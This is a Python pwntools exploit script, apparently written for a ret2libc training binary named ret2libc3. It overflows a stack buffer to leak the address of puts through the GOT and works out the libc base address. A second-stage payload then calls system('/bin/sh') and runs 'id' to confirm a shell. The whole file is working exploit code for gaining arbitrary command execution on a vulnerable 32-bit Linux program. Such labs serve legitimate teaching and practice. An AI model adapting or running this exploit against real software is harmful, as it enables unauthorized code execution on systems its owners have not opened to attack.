#!/usr/bin/env python3
from pwn import *
import time

context(arch="i386", os="linux", log_level="info")

OFFSET = 112
PUTS_PLT = 0x08048460
PUTS_GOT = 0x0804A018
MAIN = 0x08048618

libc = ELF("../bin/ret2libc/ret2libc3/libc.so", checksec=False)
system_off = libc.symbols["system"]
binsh_off = next(libc.search(b"/bin/sh"))

leak_payload = b"A" * OFFSET
leak_payload += p32(PUTS_PLT) + p32(MAIN) + p32(PUTS_GOT)

p = process("../run/ret2libc3")
p.recvuntil(b"find it !?")
p.sendline(leak_payload)
leak = u32(p.recv(4))
libc_base = leak - libc.symbols["puts"]
log.info("puts leak = %#x", leak)
log.info("libc base = %#x", libc_base)

STAGE2_OFFSET = 104
payload = b"A" * STAGE2_OFFSET
payload += p32(libc_base + system_off) + p32(0xDEADBEEF)
payload += p32(libc_base + binsh_off)

p.recvuntil(b"find it !?")
p.sendline(payload)
time.sleep(0.8)
p.sendline(b"echo RET2LIBC3_OK; id; exit")
print(p.recvall(timeout=3).decode(errors="replace"))
